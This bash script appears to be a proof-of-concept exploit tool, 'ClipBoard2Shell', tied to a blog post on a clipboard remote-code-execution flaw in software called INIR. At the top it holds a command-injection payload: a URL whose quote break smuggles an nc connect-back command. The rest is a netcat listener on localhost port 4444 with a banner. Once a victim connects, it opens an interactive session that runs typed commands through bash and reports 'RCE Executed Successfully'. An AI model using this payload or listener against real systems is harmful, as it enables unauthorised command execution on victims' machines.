#!/usr/bin/env bash

Author="amdelulu"
Site="https://www.amdelulu.club/blog/inir-clipboard-rce/"
Payload=$(cat <<'EOF'
Payload: https://x1';nc$IFS'127.0.0.1'$IFS'4444';:'y
EOF
)
HOST="127.0.0.1"
PORT="4444"

# ── palette ─────────────────────────────────────────────────────────
if [[ -t 1 ]]; then
  RED=$'\033[0;31m'; GREEN=$'\033[0;32m'; YELLOW=$'\033[1;33m'
  CYAN=$'\033[0;36m'; BLUE=$'\033[0;34m'; MAGENTA=$'\033[0;35m'
  BOLD=$'\033[1m'; DIM=$'\033[2m'; NC=$'\033[0m'
else
  RED='' GREEN='' YELLOW='' CYAN='' BLUE='' MAGENTA='' BOLD='' DIM='' NC=''
fi

# ── status tags (server console only, never sent to the peer) ──────
say()  { printf '%s\n' "$*" >&2; }
ok()   { say "${GREEN}[Done]${NC}   $*"; }
info() { say "${CYAN}[i]${NC}      $*"; }
warn() { say "${YELLOW}[!]${NC}      $*"; }
fail() { say "${RED}[Error]${NC}  $*"; }
ts()   { date '+[%H:%M:%S]'; }

# ── rainbow banner ────────────────────────────────────────────────────
banner() {
  local palette=("$RED" "$YELLOW" "$GREEN" "$CYAN" "$BLUE" "$MAGENTA")
  local i=0 line
  cat << 'EOF' | sed -e "s|{Author}|$Author|g" -e "s|{Site}|$Site|g" | while IFS= read -r line; do
   _____ _ _       ____                      _ ___   _____ _          _ _
  / ____| (_)     |  _ \                    | |__ \ / ____| |        | | |
 | |    | |_ _ __ | |_) | ___   __ _ _ __ __| |  ) | (___ | |__   ___| | |
 | |    | | | '_ \|  _ < / _ \ / _` | '__/ _` | / / \___ \| '_ \ / _ \ | |
 | |____| | | |_) | |_) | (_) | (_| | | | (_| |/ /_ ____) | | | |  __/ | |
  \_____|_|_| .__/|____/ \___/ \__,_|_|  \__,_|____|_____/|_| |_|\___|_|_|
            | |
            |_|                           INIR ClipBoard2Shell by {Author}
                                          Blog Cover: {Site}
EOF
    printf '%s%s%s\n' "${palette[$(( i++ % ${#palette[@]} ))]}" "$line" "$NC"
    sleep 0.035
  done
}

# ── fake boot sequence ────────────────────────────────────────────────
boot() {
  local msg=$1 i
  printf '%s[i]%s      %s' "$CYAN" "$NC" "$msg" >&2
  for i in 1 2 3; do printf '.' >&2; sleep 0.18; done
  printf '\n' >&2
}

# ── braille spinner ─────────────────────────────────────────────────
SPIN_PID=''
start_spinner() {
  (
    local frames=('⠋' '⠙' '⠹' '⠸' '⠼' '⠴' '⠦' '⠧' '⠇' '⠏') f
    while :; do
      for f in "${frames[@]}"; do
        printf '\r%s%s%s Waiting for a peer on %s%s:%s%s %s(ctrl-c to quit)%s' \
          "$CYAN" "$f" "$NC" "$BOLD" "$HOST" "$PORT" "$NC" "$DIM" "$NC" >&2
        sleep 0.08
      done
    done
  ) &
  SPIN_PID=$!
}

stop_spinner() {
  if [[ -n "$SPIN_PID" ]]; then
    kill "$SPIN_PID" 2>/dev/null
    wait "$SPIN_PID" 2>/dev/null
    SPIN_PID=''
  fi
  printf '\r\033[2K' >&2
}

# ── peer detection (Linux via ss, macOS via lsof) ────────────────────
peer_ip() {
  if command -v ss >/dev/null 2>&1; then
    ss -tn state established "( sport = :$PORT )" 2>/dev/null \
      | awk 'NR>1 {print $4}' | cut -d: -f1 | head -n1
  elif command -v lsof >/dev/null 2>&1; then
    lsof -nP -iTCP:"$PORT" -sTCP:ESTABLISHED 2>/dev/null \
      | awk 'NR>1 {print $9}' | cut -d'>' -f2 | cut -d: -f1 | head -n1
  fi
}

wait_connected() {
  local ip
  while :; do
    ip=$(peer_ip)
    [[ -n "$ip" ]] && { printf '%s' "$ip"; return 0; }
    kill -0 "$NC_PID" 2>/dev/null || return 1
    sleep 0.15
  done
}

# ── local session: prompt/input stay in this terminal ─────────────────
emit() {
  printf '%s\n' "$*"          # to socket via stdout redirect
  printf '%s\n' "$*" > /dev/tty
}

tty_prompt() {
  printf '\033[1;32mClipBoard2Shell\033[0m \033[1;36m~\033[0m$> ' | tee /dev/tty
}

run_local_session() {
  local ip=$1 cmd out rc

  emit $'\033[1;36m┌─[ ClipBoard2Shell ] LOCAL session opened'"${ip:+ from $ip}"$'\033[0m'
  emit $'\033[1;36m└─ RCE Executed Successfully !; Your System, Your Art.\033[0m'
  tty_prompt

  while IFS= read -r cmd < /dev/tty 2>/dev/null; do
    cmd="${cmd%$'\r'}"

    case "$cmd" in
      '')
        ;;
      exit|quit)
        say "${YELLOW}[i]${NC}      local session closed ${DIM}$(ts)${NC}"
        emit $'\033[1;33m[*] bye!\033[0m'
        return 0
        ;;
      clear)
        printf '\033[2J\033[H' > /dev/tty
        printf '\033[2J\033[H'
        ;;
      help)
        emit 'builtins: help, clear, exit | quit — everything else runs in bash'
        ;;
      *)
        say "${BLUE}[>]${NC}      ${BOLD}${cmd}${NC} ${DIM}$(ts)${NC}"
        out=$(bash -c "$cmd" 2>&1); rc=$?
        [[ -n "$out" ]] && emit "$out"
        if (( rc == 0 )); then
          ok "executed '${cmd}' ${DIM}(exit 0)${NC}"
        else
          fail "'${cmd}' exited with code ${rc}"
        fi
        ;;
    esac

    tty_prompt
  done

  return 1
}

# ── main loop ─────────────────────────────────────────────────────────
main() {
  command -v nc >/dev/null 2>&1 || { fail "nc (netcat) not found in PATH"; exit 1; }
  if ! command -v ss >/dev/null 2>&1 && ! command -v lsof >/dev/null 2>&1; then
    fail "need ss or lsof to detect peers"
    exit 1
  fi

  banner
  boot "loading ClipBoard2Shellmodules"
  boot "binding local shell to ${HOST}:${PORT}"

  local SEND round=0 ip start dur SESSION_PID
  SEND="$(mktemp -u)"
  mkfifo "$SEND" 2>/dev/null || { fail "cannot create FIFO at $SEND"; exit 1; }

  trap 'stop_spinner; rm -f "$SEND"' EXIT
  trap 'printf "\n%sshutting down ClipBoard2Shell%s\n" "$DIM" "$NC" >&2; exit 130' INT TERM


  while true; do
    round=$((round + 1))
    info "round ${BOLD}#${round}${NC} — peer command: ${BOLD}nc ${HOST} ${PORT}${NC} ${DIM}$(ts)${NC}"
    warn "The ClipBoard2Shellprompt will open in THIS terminal after the peer connects."
    ok $Payload



    # <> keeps the FIFO from blocking before the local session starts writing.
    nc -N -l -s "$HOST" -p "$PORT" <> "$SEND" > /dev/null 2>&1 &
    NC_PID=$!

    start_spinner
    start=$(date +%s)

    if ip=$(wait_connected); then
      stop_spinner
      ok "${BOLD}connection received${NC} from ${YELLOW}${ip}${NC} ${DIM}$(ts)${NC}"
    else
      stop_spinner
      fail "listener died on round #${round} — is port ${PORT} already in use?"
      wait "$NC_PID" 2>/dev/null
      sleep 1
      continue
    fi

    if [[ ! -r /dev/tty || ! -w /dev/tty ]]; then
      fail "/dev/tty is not available; cannot open the local shell here"
      kill "$NC_PID" 2>/dev/null
      wait "$NC_PID" 2>/dev/null
      continue
    fi

    run_local_session "$ip" > "$SEND" &
    SESSION_PID=$!
    if ! wait "$SESSION_PID" 2>/dev/null; then
      kill "$NC_PID" 2>/dev/null
      wait "$NC_PID" 2>/dev/null
      fail "terminal input ended; stopping listener"
      exit 1
    fi

    kill "$NC_PID" 2>/dev/null
    wait "$NC_PID" 2>/dev/null

    dur=$(( $(date +%s) - start ))
    info "session ended ${DIM}— lasted ${dur}s, restarting listener${NC}"
    sleep 0.4
  done
}

main "$@"